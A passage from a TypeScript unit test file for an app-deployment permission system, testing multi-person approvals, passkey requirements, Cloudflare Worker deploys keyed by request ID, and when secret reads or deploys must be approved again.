      expect(await effects(f, asked)).toContain("on the machine box");
      // With control of it, Kim can.
      f.grant("attic", "kim", { targetKind: "card" });
      expect(await effects(f, await ensure(f, "compose", { cardId: "blog" }))).toContain("the machine attic");
    });
  });

  describe("that takes uploads without a limit", () => {
    const signedIn = [{ who: { kind: "member", name: KERNEL_SETS.signedIn.name }, level: "use" }];
    const fills = async (f: Fixture, asked: Answer) => {
      expect(asked).toMatchObject(asks);
      const several = await f.view("owner", asked.askId!);
      const { effects, kinds } = f.asks().find(({ id }) => id === asked.askId) ?? {};
      const lines =
        several?.decision?.lines ?? effects!.map((text, at) => ({ text, kind: kinds![at]! as string }));
      return lines.flatMap(({ kind, text }) => (text.includes("can upload files") ? [[kind, text]] : []));
    };
    const make = (f: Fixture, wires: object[], more: object = { unlimitedUploads: true }) =>
      ensure(f, "site", { suggest: { room: "Garden", wires }, ...more });
    const says = (who: string) => [
      [
        "public",
        `${who} can upload files, with no limit on all of them together. Cloudflare charges for storage above 10 GB.`,
      ],
    ];
    const askOne = (f: Fixture) => {
      f.unshare();
      f.grant("garden", "bot", { asks: "owner" });
    };
    /** Who of the strangers can fill the Site once it is live, as the map says it. */
    const open = (f: Fixture) =>
      Object.fromEntries(openUploads(loadGraph(f.sql), Date.now(), undefined, true));

    scenario("says it to one person, whose approval covers everything until strangers upload", async (f) => {
      askOne(f);
      const asked = await make(f, signedIn);
      expect(await fills(f, asked)).toEqual(says("Anyone who signs in"));
      const answer = { answer: "approve", duration: "forever", targetScope: "room", opScope: "level" };
      expect(await f.op("owner", "ask.answer", { askId: asked.askId, ...answer })).toMatchObject({
        ok: true,
      });
      expect(await make(f, signedIn)).toMatchObject({ ok: true, data: { created: true } });
      expect(wires(f)).toContainEqual({ who: KERNEL_SETS.signedIn.id, level: "use" });
      const release = f.releaseOf("web", { active: { uploads: { enabled: true } } });
      const { data, askId } = await release.deploy();
      expect(askId).toBeUndefined();
      await release.upload(data.revision);
      expect((await release.activate(data.revision)).ok).toBe(true);
      expect(open(f)).toEqual({ web: "signed-in" });
    });

    scenario("says it to both", async (f) => {
      expect(await fills(f, await make(f, signedIn))).toEqual(says("Anyone who signs in"));
    });

    for (const [name, setup] of [
      ["one person", askOne],
      ["both", () => {}],
    ] as const)
      scenario(
        `says it to ${name} for a Room that strangers may use, and nothing for a private app`,
        async (f) => {
          setup(f);
          const wires = [{ who: { kind: "everyone" }, level: "view" }];
          const closed = await make(f, wires);
          expect(await fills(f, closed)).toEqual([]);
          expect(await fills(f, await make(f, signedIn, {}))).toEqual([]);
          f.grant("garden", "everyone", { level: "use" });
          // The page of before says less than an approval would do now.
          const again = await make(f, wires);
          expect(again.askId).not.toBe(closed.askId);
          expect(await fills(f, again)).toEqual(says("Anyone on the internet"));
        },
      );
  });

  scenario("says who gets in, as the page of one approver does", async (f) => {
    const lines = async (asked: Answer) => (await f.view("owner", asked.askId!))!.decision!.lines;
    const opens = async (asked: Answer) =>
      (await lines(asked)).filter(({ kind }) => kind === "public").map(({ text }) => text);
    putMember(f.sql, {
      kind: "leaf",
      id: "jo",
      verifier: "person",
      externalId: "jo@example.com",
      body: { name: "Jo" },
    });
    putMember(f.sql, { kind: "set", id: "crowd", body: { name: "Crowd" } });
    addMemberEdge(f.sql, "crowd", "everyone");
    putMember(f.sql, {
      kind: "leaf",
      id: "guest",
      verifier: "person",
      externalId: "guest@example.com",
      body: { name: "Guest", guest: true },
    });
    const wire = (name: string, more: object = {}) => ({
      who: { kind: "member", name },
      level: "view",
      ...more,
    });
    const wires = [
      wire("Everyone"),
      wire("Crowd"),
      wire("Crowd", { needsPasskey: true }),
      wire("Crowd", { asks: "Guest" }),
    ];
    // Kim may open all of it, but controls one operation only. The guest has to ask each time.
    f.sql.exec("UPDATE members SET body=json_set(body,'$.name','Kim') WHERE id='kim'");
    f.grant("garden", "kim", { level: "view" });
    f.grant("garden", "guest", { level: "use", asks: "owner" });
    f.shareAll([{ id: "kim-exec", who: "kim", targetId: "garden", ops: ["compose.exec"], requirements: [] }]);
    const asked = await ensure(f, "site", {
      suggest: { room: "Garden", wires },
      envSummary: [{ key: "TOKEN", kind: "secret", optional: true }],
    });
    expect(await opens(asked)).toEqual([
      "The person or group Everyone may open it. That includes anyone without a login.",
      // Another share has the same name.
      "The person or group Crowd (crowd) may open it. That includes anyone without a login.",
    ]);
    const page = await effects(f, asked);
    expect(page).toMatch(/Who gets in through its Room: .*Jo \(control\)/);
    expect(page).toContain("Kim (control, limited)");
    expect(page).toContain("Guest (use, limited)");
    expect(page).toContain("with a passkey.");
    expect(page).toMatch(/Left out: the Wire for Crowd: The approver .*[^.]\.$/m);
    expect(page).toContain("Gets the secrets: TOKEN (if it is set)");

    // Jo cannot see the Room, so its people only count.
    machines(f, "box");
    den(f);
    f.awake.add("box");
    f.unguarded.add("box");
    putCard(f.sql, card("proxy", { roomId: "garden", capabilities: { proxy: {} } }));
    f.shareWith("everyone", { targetId: "proxy" });
    f.grant("shed", "jo");
    f.share(TWO, { targetKind: "card", targetId: "box" });
    const app = await ensure(f, "compose", { cardId: "blog", suggest: { room: "den" }, proxies: ["proxy"] });
    expect(await opens(app)).toEqual(["Anyone can already call proxy and spend its key."]);
    const other = await effects(f, app);
    expect(other).toContain(
      "Outside its containers: Its machine does not confirm that it checks Compose files",
    );
    expect(other).toMatch(/Who gets in through its Room: .*\d more\./);
  });

  /** Several shares of the bot at once. `share` holds one. */
  const shares = (f: Fixture, ...wires: { id: string; targetId: string; [more: string]: unknown }[]) =>
    f.shareAll(wires);

  scenario("refuses when the request would ask other people than the ones who lend", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.unshare();
    const pair = await (crypto.subtle.generateKey({ name: "ECDSA", namedCurve: "P-256" }, true, [
      "sign",
    ]) as Promise<CryptoKeyPair>);
    const { kty, crv, x, y } = (await crypto.subtle.exportKey("jwk", pair.publicKey)) as JsonWebKey;
    f.trust([
      {
        id: "ci",
        issuer: "https://ci.example.com",
        algorithm: "ES256",
        predicate: "tested",
        subject: "revision",
        maxLifetimeMs: HOUR,
        publicKey: { kty, crv, x, y },
      },
    ]);
    const check = {
      kind: "signed-check",
      predicate: "tested",
      subject: "revision",
      parameters: {},
      issuers: ["ci"],
    };
    shares(
      f,
      { id: "a", targetId: "garden", requirements: [check, approval("owner")] },
      { id: "b", targetId: "garden", requirements: [approval("jo"), approval("kim")] },
    );
    const refused = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(refused.error?.message).toContain("approvals");
    expect(f.requests()).toEqual([]);
  });

  scenario("refuses plainly when nobody can answer, also for an app that starts something", async (f) => {
    machines(f, "box");
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    const handler = { kind: "command", run: "echo hi", runOn: "Deploy machines" };
    const refused = await ensure(f, "site", { uploads: [{ on: "site.uploaded", where: {}, handler }] });
    expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(refused.error!.message).toContain("approvals");
    expect(f.requests()).toEqual([]);
  });

  scenario("lends nothing of a person who is not asked", async (f) => {
    machines(f, "box");
    f.grant("garden", "kim");
    f.unshare();
    // Nobody signs this check, so the request runs on the other share, and the owner is not asked.
    const check = {
      kind: "signed-check",
      predicate: "tested",
      subject: "revision",
      parameters: {},
      issuers: ["ci"],
    };
    shares(
      f,
      { id: "a", targetId: "garden", requirements: [check, approval("owner")] },
      { id: "b", targetId: "garden", requirements: [approval("jo"), approval("kim")] },
    );
    const refused = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(refused.error!.message).toMatch(/card:(box|zone-example_com)/);
    const wires = [{ who: { kind: "email", email: "new@example.com" }, level: "control" }];
    const asked = await ensure(f, "site", { suggest: { room: "Garden", wires } });
    expect(await effects(f, asked)).toContain("a new Member needs control on kitshn");
    for (const who of ["jo", "kim"]) await f.approve(who, asked.askId);
    expect(await ensure(f, "site", { suggest: { room: "Garden", wires } })).toMatchObject({ ok: true });
    expect(f.sql.exec("SELECT 1 FROM members WHERE external_id='new@example.com'").toArray()).toEqual([]);
  });

  scenario("asks an approver to verify only for what they approve", async (f) => {
    machines(f, "box");
    den(f);
    const verify = (maxAgeMs: number) => ({ kind: "verification", methods: ["access-passkey"], maxAgeMs });
    shares(
      f,
      { id: "jo-box", who: "jo", targetKind: "card", targetId: "box", requirements: [verify(600_000)] },
      { id: "jo-den", who: "jo", targetId: "den", requirements: [verify(3_600_000)] },
      { id: "share", targetKind: "card", targetId: "box", requirements: TWO },
    );
    const asked = await ensure(f, "compose", { suggest: { room: "Den" } });
    const row = (await f.view("jo", asked.askId!))!.rows.find((each) => each.actions.includes("approve"))!;
    const response = { requestId: asked.askId, rowId: row.id, nonce: row.nonce, action: "approve" };
    const { requirements } = await f.identity<{ requirements: { maxAgeMs: number }[] }>(
      "jo",
      "requirements",
      {
        response,
      },
    );
    expect(requirements.map((each) => each.maxAgeMs)).toEqual([600_000]);
  });

  scenario("counts nobody as enough who may not approve their own request", async (f) => {
    machines(f, "box");
    // The bot and the owner are one person. Kim, the other one of the team, does not control the machine.
    putMember(f.sql, { kind: "identity", id: "one", body: { name: "One" } });
    for (const id of ["owner", "bot"]) addMemberEdge(f.sql, "one", id);
    putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
    for (const id of ["owner", "kim"]) addMemberEdge(f.sql, "team", id);
    f.grant("garden", "kim");
    f.grant("shed", "jo");
    shares(
      f,
      { id: "share", targetId: "garden", requirements: [{ ...approval("team"), self: false }] },
      { id: "box", targetKind: "card", targetId: "box", requirements: [approval("jo")] },
    );
    f.share(TWO, { id: "zone", targetKind: "card", targetId: "zone-example_com", level: "use" });
    f.shareWith("jo", { targetId: "zone-example_com" });
    const asked = await ensure(f, "compose", { hostnames: ["web.example.com"] });
    expect(asked).toMatchObject({ ...asks, identityRequest: true });
  });

  scenario("ends when a proxy of the app opens to everyone", async (f) => {
    machines(f, "box");
    putCard(f.sql, card("proxy", { roomId: "garden", capabilities: { proxy: {} } }));
    const asked = await ensure(f, "compose", { proxies: ["proxy"] });
    expect(await effects(f, asked)).not.toContain("spend its key");
    await f.approve("owner", asked.askId);
    f.shareWith("everyone", { targetId: "proxy" });
    expect(await f.view("jo", asked.askId!)).toBeUndefined();
    expect(f.requests()).toEqual(["stale"]);
    const again = await ensure(f, "compose", { proxies: ["proxy"] });
    expect(await effects(f, again)).toContain("Anyone can already call proxy and spend its key.");
  });

  scenario("lets an approver lend what the caller could only do with a passkey", async (f) => {
    f.share(TWO, { who: "kim" });
    f.grant("zone-example_com", "kim", { targetKind: "card", level: "use", needsPasskey: true });
    const make = () => f.op("kim", "deploy.ensure_card", recipe("site", { hostnames: ["web.example.com"] }));
    const asked = await make();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await make()).toMatchObject({ ok: true, data: { created: true } });
  });

  scenario("picks a machine that is awake after a request ran out", async (f) => {
    machines(f, "box", "attic");
    f.awake.add("box");
    const first = await ensure(f, "compose");
    expect(await effects(f, first)).toContain("on the machine box");
    f.advance(25 * HOUR);
    f.awake.delete("box");
    f.awake.add("attic");
    const second = await ensure(f, "compose");
    expect(second.askId).not.toBe(first.askId);
    expect(await effects(f, second)).toContain("on the machine attic");
  });

  byRun("starts its workflow run again for each of its two requests", async (f) => {
    const { cardId: _, ...input } = recipe("site");
    const make = () => f.run("9", FILES, { name: "deploy.ensure_card", input });
    const asked = await make();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    await f.settle();
    expect(f.github.started).toEqual(["9"]);
    const made = await make();
    expect(made).toMatchObject({ ok: true, data: { created: true } });
    const { cardId } = made.data;
    const deploy = async () =>
      f.run("9", FILES, {
        name: "release.deploy",
        input: { cardId, manifest: await manifestOf(FILES, { hostnames: [] }) },
      });
    const files = await deploy();
    expect(files).toMatchObject(asks);
    await both(f, files.askId);
    await f.settle();
    expect(f.github.started).toEqual(["9", "9"]);
    expect(await deploy()).toMatchObject({ ok: true });
  });

  byRun(
    "asks several people for a build where only they can give the machine, and one person for another machine",
    async (f) => {
      machines(f, "box", "attic");
      const capabilities = { workload: { driver: "site", repoId: "777", appKey: "app" } };
      putCard(f.sql, card("code", { roomId: "shed", capabilities }));
      f.grant("code", "shop", { targetKind: "card" });
      f.share(TWO, { targetKind: "card", targetId: "box", who: "shop" });
      f.grant("box", "jo", { targetKind: "card" });
      f.changed();
      const build = (runOn: string[]) => ({
        name: "subscriptions.replace",
        input: {
          source: "acme/shop",
          expected: [],
          keep: [],
          specs: [
            {
              on: "github.tagged",
              where: { subject: "code" },
              runOn,
              handler: { kind: "command", run: "make" },
              recipe: { source: "acme/shop", name: "build" },
            },
          ],
        },
      });
      const asked = await f.run("6", FILES, build(["box", "attic"]));
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      const [ask] = f.sql.exec<{ spec: string }>("SELECT spec FROM asks WHERE id=?", asked.askId!).toArray();
      expect(JSON.parse(ask!.spec).requirements).toEqual([
        { targetKind: "card", targetId: "attic", level: "control", op: "events.run" },
      ]);
      const several = await f.run("5", FILES, build(["box"]));
      expect(several, JSON.stringify(several)).toMatchObject(asks);
      // The run starts again by itself after the last approval, and the same call goes through.
      await both(f, several.askId);
      await f.settle();
      expect(f.github.started).toEqual(["5"]);
      const done = await f.run("5", FILES, build(["box"]));
      expect(done, JSON.stringify(done)).toMatchObject({ ok: true, data: { changed: 1 } });
    },
  );

  scenario("is refused without such a share", async (f) => {
    f.unshare();
    expect(await ensure(f)).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
  });
});

scenario(
  "a Worker deploy finds its approvals with another request ID, as each run of the CLI has",
  async (f) => {
    const input = JSON.stringify(await f.workerPlan());
    const deploy = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", input, {
          "x-kitshn-request-id": crypto.randomUUID(),
        })
      ).json<Answer>();
    const first = await deploy();
    expect(first).toMatchObject(asks);
    await both(f, first.askId);
    const next = await deploy();
    expect({ answer: next, states: f.requests() }).toMatchObject({
      answer: { ok: true, data: { upload: expect.any(Array) } },
      states: ["consumed"],
    });
  },
);

scenario("a Worker deploy with the same request ID asks again when another version went live", async (f) => {
  const input = JSON.stringify(await f.workerPlan());
  const deploy = async () =>
    (
      await f.post("bot", "/op/cf-app.deploy", input, {
        "x-kitshn-request-id": "worker1",
      })
    ).json<Answer>();
  const first = await deploy();
  expect(first).toMatchObject(asks);
  await both(f, first.askId);
  f.workers.live("api", "somebody-else");
  const next = await deploy();
  expect(next, JSON.stringify(next)).toMatchObject(asks);
  expect(next.askId).not.toBe(first.askId);
  expect((await deploy()).askId).toBe(next.askId);
  expect(f.workers.uploads).toHaveLength(0);
});

scenario("a newer move to a Site ends the approved deploy of the same app as a Worker", async (f) => {
  const hostnames = ["api.example.com"];
  const capabilities = { workload: { driver: "cf-worker", script: "api", hostnames } };
  putCard(f.sql, card("api", { roomId: "garden", placeId: "place-edge", capabilities }));
  const worker = await f.deployWorker();
  expect(worker).toMatchObject(asks);
  await both(f, worker.askId);
  const site = await f.releaseOf("api", { move: true, hostnames }).deploy();
  expect(site).toMatchObject(asks);
  const state = (await f.view("jo", worker.askId!))?.state;
  const retry = await f.deployWorker();
  expect({ state, runs: retry.ok }).toEqual({ state: "stale", runs: false });
});

scenario("a Worker deploy whose answer got lost says its files again, and goes live once", async (f) => {
  const send = async () =>
    (
      await f.post("bot", "/op/cf-app.deploy", JSON.stringify(await f.workerPlan()), {
        "x-kitshn-request-id": "worker1",
      })
    ).json<Answer>();
  await both(f, (await send()).askId);
  const started = await send();
  expect(started).toMatchObject({ ok: true, data: { upload: expect.any(Array) } });
  expect(await send()).toEqual(started);
  await f.uploadWorker(started.data.upload);
  const live = await send();
  expect(live).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
  // Now it is done, so its answer is kept.
  expect(await send()).toEqual(live);
  expect(f.workers.uploads).toHaveLength(1);
  expect(f.requests()).toEqual(["consumed"]);
});

scenario("a waiting call says when its request ID cannot find the request", async (f) => {
  const send = async (name: string, input: object, requestId: string) =>
    (await f.post("bot", "/op/" + name, JSON.stringify(input), { "x-kitshn-request-id": requestId })).json<
      Answer & { requestRecovery?: string }
    >();
  const status = async (requestId: string) => (await f.op("bot", "command.status", { requestId })).data;
  const plan = await send("cf-app.deploy", await f.workerPlan(), "worker");
  expect(plan).toMatchObject({ ...asks, requestRecovery: "unavailable" });
  const rename = { roomId: "garden", name: "Orchard" };
  const first = await send("room.rename", rename, "first");
  expect(first).toMatchObject(asks);
  expect(first.requestRecovery).toBeUndefined();
  expect(await status("first")).toMatchObject({ outcome: "ask", askId: first.askId });
  expect(await send("room.rename", rename, "second")).toMatchObject({
    askId: first.askId,
    requestRecovery: "unavailable",
  });
});
scenario("a call with another request ID finishes the request that it names", async (f) => {
  const send = async (requestId: string, parent?: string) =>
    (
      await f.post("bot", "/op/room.rename", JSON.stringify({ roomId: "garden", name: "Orchard" }), {
        "x-kitshn-request-id": requestId,
        ...(parent ? { "x-kitshn-request-parent": parent } : {}),
      })
    ).json<Answer>();
  const first = await send("first");
  expect(first).toMatchObject(asks);
  expect((await send("second")).askId).toBe(first.askId);
  await both(f, first.askId);
  const done = await send("second", first.askId);
  expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
});

scenario(
  "a Worker deploy that nobody could confirm does not run again under its request ID, also with an own right",
  async (f) => {
    const plan = JSON.stringify(await f.workerPlan());
    const send = async () =>
      (
        await f.post("bot", "/op/cf-app.deploy", plan, { "x-kitshn-request-id": "lost-final" })
      ).json<Answer>();
    await both(f, (await send()).askId);
    await f.uploadWorker((await send()).data.upload);
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send()).data).toEqual({ script: "api" });
    expect(f.workers.uploads).toHaveLength(1);
    // The caller now also has a direct grant. The first command is still committed.
    f.grant("garden", "bot");
    await send();
    expect(f.workers.uploads).toHaveLength(1);
  },
);

scenario("deleting a value asks again when another one took its place", async (f) => {
  const key = { cardId: "api", key: "COLOR", preview: false };
  const write = (value: string) => f.op("owner", "values.set", { ...key, value });
  expect(await write("red")).toMatchObject({ ok: true });
  const remove = () => f.op("bot", "values.delete", key);
  const asked = await remove();
  await both(f, asked.askId);
  expect(await write("blue")).toMatchObject({ ok: true });
  expect(await remove()).toMatchObject(asks);
});

scenario("deleting a value asks again when it would take a new value for previews too", async (f) => {
  const key = { cardId: "api", key: "COLOR", preview: false };
  expect(await f.op("owner", "values.set", { ...key, value: "red" })).toMatchObject({ ok: true });
  const remove = () => f.op("bot", "values.delete", key);
  const asked = await remove();
  await both(f, asked.askId);
  expect(await f.op("owner", "values.set", { ...key, preview: true, value: "blue" })).toMatchObject({
    ok: true,
  });
  expect(await remove()).toMatchObject(asks);
});

scenario(
  "nobody is asked for a preview value without its value, when the caller may know that",
  async (f) => {
    f.grant("garden", "bot", { ops: ["secrets.list"] });
    const result = await f.op("bot", "values.set", {
      cardId: "api",
      key: "COLOR",
      value: "red",
      preview: true,
    });
    expect(result.askId).toBeUndefined();
    expect(f.requests()).toEqual([]);
  },
);

scenario("reading the keys of an app asks again when the caller may read another source", async (f) => {
  const value = { cardId: "site", key: "COLOR", value: "red", preview: false };
  expect(await f.op("owner", "secrets.set", value)).toMatchObject({ ok: true });
  const read = () =>
    f.op("bot", "stores.env", {
      cardId: "api",
      env: { COLOR: { kind: "secret", from: "site" } },
    });
  const asked = await read();
  expect(asked).toMatchObject(asks);
  await both(f, asked.askId);
  const first = await read();
  expect(first).toMatchObject({ ok: true, data: { values: {} } });
  expect(Object.keys(first.data.values)).toHaveLength(0);
  f.shareWith("bot", { level: "control", ops: ["secrets.read.COLOR"] });
  const next = await read();
  expect(Object.keys(next.data?.values ?? {})).toHaveLength(0);
  expect(next).toMatchObject(asks);
});

scenario(
  "a Worker deploy without approvals that nobody could confirm does not run again under its request ID",
  async (f) => {
    const plan = JSON.stringify({ cardId: "api", module: "export default {}" });
    const send = async () =>
      (
        await f.post("owner", "/op/cf-app.deploy", plan, { "x-kitshn-request-id": "lost-direct" })
      ).json<Answer>();
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send()).data).toEqual({ script: "api" });
    expect(f.workers.uploads).toHaveLength(1);
    await send();
    expect(f.workers.uploads).toHaveLength(1);
  },
);

scenario("reading the keys of an app asks again when they come from another card", async (f) => {
  for (const id of ["site", "app"]) {
    const value = { cardId: id, key: "COLOR", value: id, preview: false };
    expect(await f.op("owner", "secrets.set", value)).toMatchObject({ ok: true });
    f.grant(id, "bot", { targetKind: "card", ops: ["secrets.read.COLOR"] });
  }
  const bind = (id: string) =>
    f.op("owner", "stores.set_bindings", {
      cardId: "api",
      bindings: { stores: [id] },
    });
  expect(await bind("site")).toMatchObject({ ok: true });
  const read = () => f.op("bot", "stores.env", { cardId: "api", env: { COLOR: { kind: "secret" } } });
  const asked = await read();
  expect(asked).toMatchObject(asks);
  await both(f, asked.askId);
  const first = await read();
  expect(first.ok && first.data.values.COLOR === "site").toBe(true);
  expect(await bind("app")).toMatchObject({ ok: true });
  const next = await read();
  expect(next.data?.values?.COLOR === "app").toBe(false);
  expect(next.askId).toEqual(expect.any(String));
});

for (const state of ["denied", "expired", "stale", "paused", "different caller"] as const)
  scenario("a read does not repeat: " + state, async (f) => {
    const key = { cardId: "api", key: "COLOR" };
    const write = (value: string) => f.op("owner", "values.set", { ...key, preview: false, value });
    await write("red");
    const read = (who = "bot") => f.op(who, "values.read", key);
    if (state === "different caller")
      f.shareAll([{ id: "kim-share", targetId: "garden", who: "kim", requirements: TWO }]);
    const asked = await read();
    expect(asked).toMatchObject(asks);
    if (state === "denied") {
      const row = (await f.view("jo", asked.askId!))!.rows.find((r) => r.actions.includes("deny"))!;
      await f.identity("jo", "respond", {
        response: { requestId: asked.askId, rowId: row.id, nonce: row.nonce, action: "deny" },
      });
    } else {
      await both(f, asked.askId);
      if (state === "expired") f.advance(DAY + 10);
      if (state === "stale") await f.op("owner", "values.delete", { ...key, preview: false });
      if (state === "paused" || state === "different caller") expect((await read()).ok).toBe(true);
      if (state === "paused") f.pause(true);
    }
    const next = await read(state === "different caller" ? "kim" : "bot");
    expect(next.ok).toBe(false);
    if (state === "paused") {
      expect(next.error?.code).toBe("paused");
      expect(f.requests()).toEqual(["consumed"]);
    } else {
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
      if (state !== "different caller") expect(f.requests()).toContain(state);
    }
  });

scenario("two calls at once change a value once", async (f) => {
  const input = { cardId: "api", key: "COLOR", value: "red", preview: false };
  const send = () => f.op("bot", "values.set", input);
  await both(f, (await send()).askId);
  const done = await Promise.all([send(), send()]);
  expect(done.filter((r) => r.ok)).toHaveLength(1);
  expect(f.requests().filter((r) => r === "consumed")).toHaveLength(1);
});

for (const n of [0, 1, 2]) {
  scenario(`an old request ID does not go on with a newer Worker deploy (${n} approvals)`, async (f) => {
    if (!n) f.grant("garden", "bot");
    if (n === 1) f.share([approval("owner")]);
    const send = async (id: string) =>
      (
        await f.post(
          "bot",
          "/op/cf-app.deploy",
          JSON.stringify({ cardId: "api", module: "export default {}", vars: { COLOR: id } }),
          { "x-kitshn-request-id": id },
        )
      ).json<Answer>();
    const allow = async (id: string) => {
      if (!n) return;
      const { askId } = await send(id);
      expect(askId).toBeDefined();
      if (n === 2) await both(f, askId);
      else
        expect(
          (
            await f.op("owner", "ask.answer", {
              askId,
              answer: "approve",
              duration: "once",
              targetScope: "card",
              opScope: "op",
            })
          ).ok,
        ).toBe(true);
    };
    await allow("red");
    f.workers.fail = { at: "/versions/", status: 503 };
    expect((await send("red")).data).toEqual({ script: "api" });
    await allow("blue");
    f.workers.fail = { at: "PUT ", status: 400 };
    expect((await send("blue")).ok).toBe(false);
    expect(f.workers.uploads).toHaveLength(1);
    await send("red");
    expect(f.workers.uploads).toHaveLength(1);
  });
}

scenario("a Worker deploy that waited a day ends, also while Cloudflare answers", async (f) => {
  f.grant("garden", "bot");
  const input = JSON.stringify(await f.workerPlan());
  const send = async () =>
    (await f.post("bot", "/op/cf-app.deploy", input, { "x-kitshn-request-id": "late" })).json<Answer>();
  await f.uploadWorker((await send()).data.upload);
  f.advance(DAY - 1000);
  const call = f.workers.call;
  Object.assign(f.workers, {
    call: (...args: Parameters<typeof call>) => {
      if (args[1].endsWith("/deployments")) f.advance(2000);
      return call(...args);
    },
  });
  await send();
  expect(f.workers.uploads).toHaveLength(0);
});

for (const change of ["binding", "value"])
  scenario(
    `reading the keys of an app after the approvals: another ${change} ${change === "binding" ? "asks again" : "does not"}`,
    async (f) => {
      const set = (id: string, value: string) =>
        f.op("owner", "values.set", {
          cardId: id,
          key: "COLOR",
          value,
          preview: false,
        });
      for (const id of ["site", "app"]) {
        expect((await set(id, id)).ok).toBe(true);
        f.grant(id, "bot", { targetKind: "card", ops: ["values.read.COLOR"] });
      }
      const bind = (id: string) =>
        f.op("owner", "stores.set_bindings", { cardId: "api", bindings: { stores: [id] } });
      expect((await bind("site")).ok).toBe(true);
      const read = () =>
        f.op("bot", "stores.env", { cardId: "api", env: { COLOR: { kind: "value", type: "string" } } });
      const asked = await read();
      await both(f, asked.askId);
      expect((await (change === "binding" ? bind("app") : set("site", "blue"))).ok).toBe(true);
      const next = await read();
      // People approve names, and not the version of a value.
      if (change === "value")
        return expect(next).toMatchObject({ ok: true, data: { values: { COLOR: "blue" } } });
      expect(next).toMatchObject(asks);
      expect(next.askId).not.toBe(asked.askId);
    },
  );

it("checking a healthy request cannot renew the grace of another failing request", async () => {
  vi.spyOn(console, "error").mockImplementation(() => {});
  const waits: Promise<unknown>[] = [];
  const prepare = vi.fn(async () => {});
  const instance = Object.assign(Object.create(ProductionKitshnV3.prototype), {
    holdsFailed: new Map(),
    ctx: { waitUntil: (work: Promise<unknown>) => waits.push(work) },
    deployRequests: () => ({
      holds: ({ request }: RunsOn) => {
        if (request === "good") return true;
        throw Error("could not check the second request");
      },
      prepare,
    }),
    endLooks: () => {},
    pushGrants: () => {},
  }) as { sessionHolds: Holds };
  expect(instance.sessionHolds(allOf("bad"), 1)).toBe(true);
  await waits[0];
  // Recheck both jobs in the same order as on a grant push.
  expect(instance.sessionHolds(allOf("good"), 30_002)).toBe(true);
  expect(instance.sessionHolds(allOf("bad"), 30_002)).toBe(false);
  expect(prepare).toHaveBeenCalledTimes(1);
});

for (const op of ["compose.logs_live", "exec.run"]) {
  scenario(
    "ordinary approval and Session survive restart with combined approvals off for " + op,
    async (f) => {
      f.unshare();
      putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
      f.flags.enabled = false;
      f.grant("garden", "bot", { asks: "owner" });
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.sites.plugins = [
        {
          plugin: "compose",
          version: "3.0.0",
          external: false,
          capability: { workload: ["compose"] },
          ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
        },
      ];
      f.restart();
      const call = () =>
        f.op(
          "bot",
          op,
          op === "exec.run"
            ? { cardId: "box", argv: ["ls"], key: f.thumbprint }
            : { cardId: "app", key: f.thumbprint },
        );
      const asked = await call();
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      expect(
        await f.op("owner", "ask.answer", {
          askId: asked.askId,
          answer: "approve",
          duration: "once",
          targetScope: "card",
          opScope: "op",
        }),
      ).toMatchObject({ ok: true });
      const opened = await call();
      expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
      const job = opened.data.jobId;
      const context = JSON.parse(
        f.sql.exec<{ context: string }>("SELECT context FROM passes WHERE job_id=?", job).one().context,
      );
      expect(context).toMatchObject({ caller: "bot", approval: { by: "owner" } });
      // The merge base wrote this context, with neither a basis nor a request.
      const requirements = [
        {
          targetKind: "card",
          targetId: op === "exec.run" ? "box" : "app",
          level: op === "exec.run" ? "control" : "use",
          op,
        },
      ];
      const oldGate = {
        caller: "bot",
        requirements,
        passkey: false,
        approval: { by: "owner", approver: "owner", passkey: false, pending: requirements },
      };
      const oldContext = { ...oldGate, stores: [], preview: false };
      expect(context).toEqual(oldContext);
      expect(
        f.sql.exec("SELECT json_extract(spec,'$.names.asked') AS names FROM asks LIMIT 1").one().names,
      ).toBeNull();
      f.sql.exec("UPDATE passes SET context=? WHERE job_id=?", JSON.stringify(oldContext), job);
      f.restart();
      expect(await f.opens(opened.data)).toMatchObject({ ok: true });
      f.report(job, { kind: "start" });
      const sessions = f.sql
        .exec<{ gates: string }>(
          "SELECT json_extract(progress,'$.sessions') AS gates FROM jobs WHERE id=?",
          job,
        )
        .one().gates;
      expect(JSON.parse(sessions)).toEqual([oldGate]);
      f.sql.exec(
        "UPDATE jobs SET progress=json_set(progress,'$.sessions',json(?)) WHERE id=?",
        JSON.stringify([oldGate]),
        job,
      );
      f.restart();
      const revoked = (graph: ReturnType<typeof loadGraph>) =>
        revokedJobs(f.sql, graph, Date.now(), () => false).get("box" as never) ?? [];
      expect(revoked(loadGraph(f.sql))).toEqual([]);
      // This is what both revisions currently do after activation followed by deactivation.
      expect(currentProjection(f.sql)!.compileOffline(revoked)).toEqual([job]);
      f.sql.exec("DELETE FROM wires WHERE id='garden-bot'");
      expect(revoked(loadGraph(f.sql))).toEqual([job]);
    },
  );
}

scenario("a machine plugin Session carries both approvals through restart", async (f) => {
  f.sites.plugins = [
    {
      plugin: "sample",
      version: "3.0.0",
      external: true,
      ops: [{ name: "sample.follow", mode: "session", level: "use" }],
    },
  ];
  putCard(
    f.sql,
    card("activity", { roomId: "garden", placeId: "box", capabilities: { "external:sample": {} } }),
  );
  f.restart();
  const send = () => f.op("bot", "sample.follow", { cardId: "activity", key: f.thumbprint });
  const asked = await send();
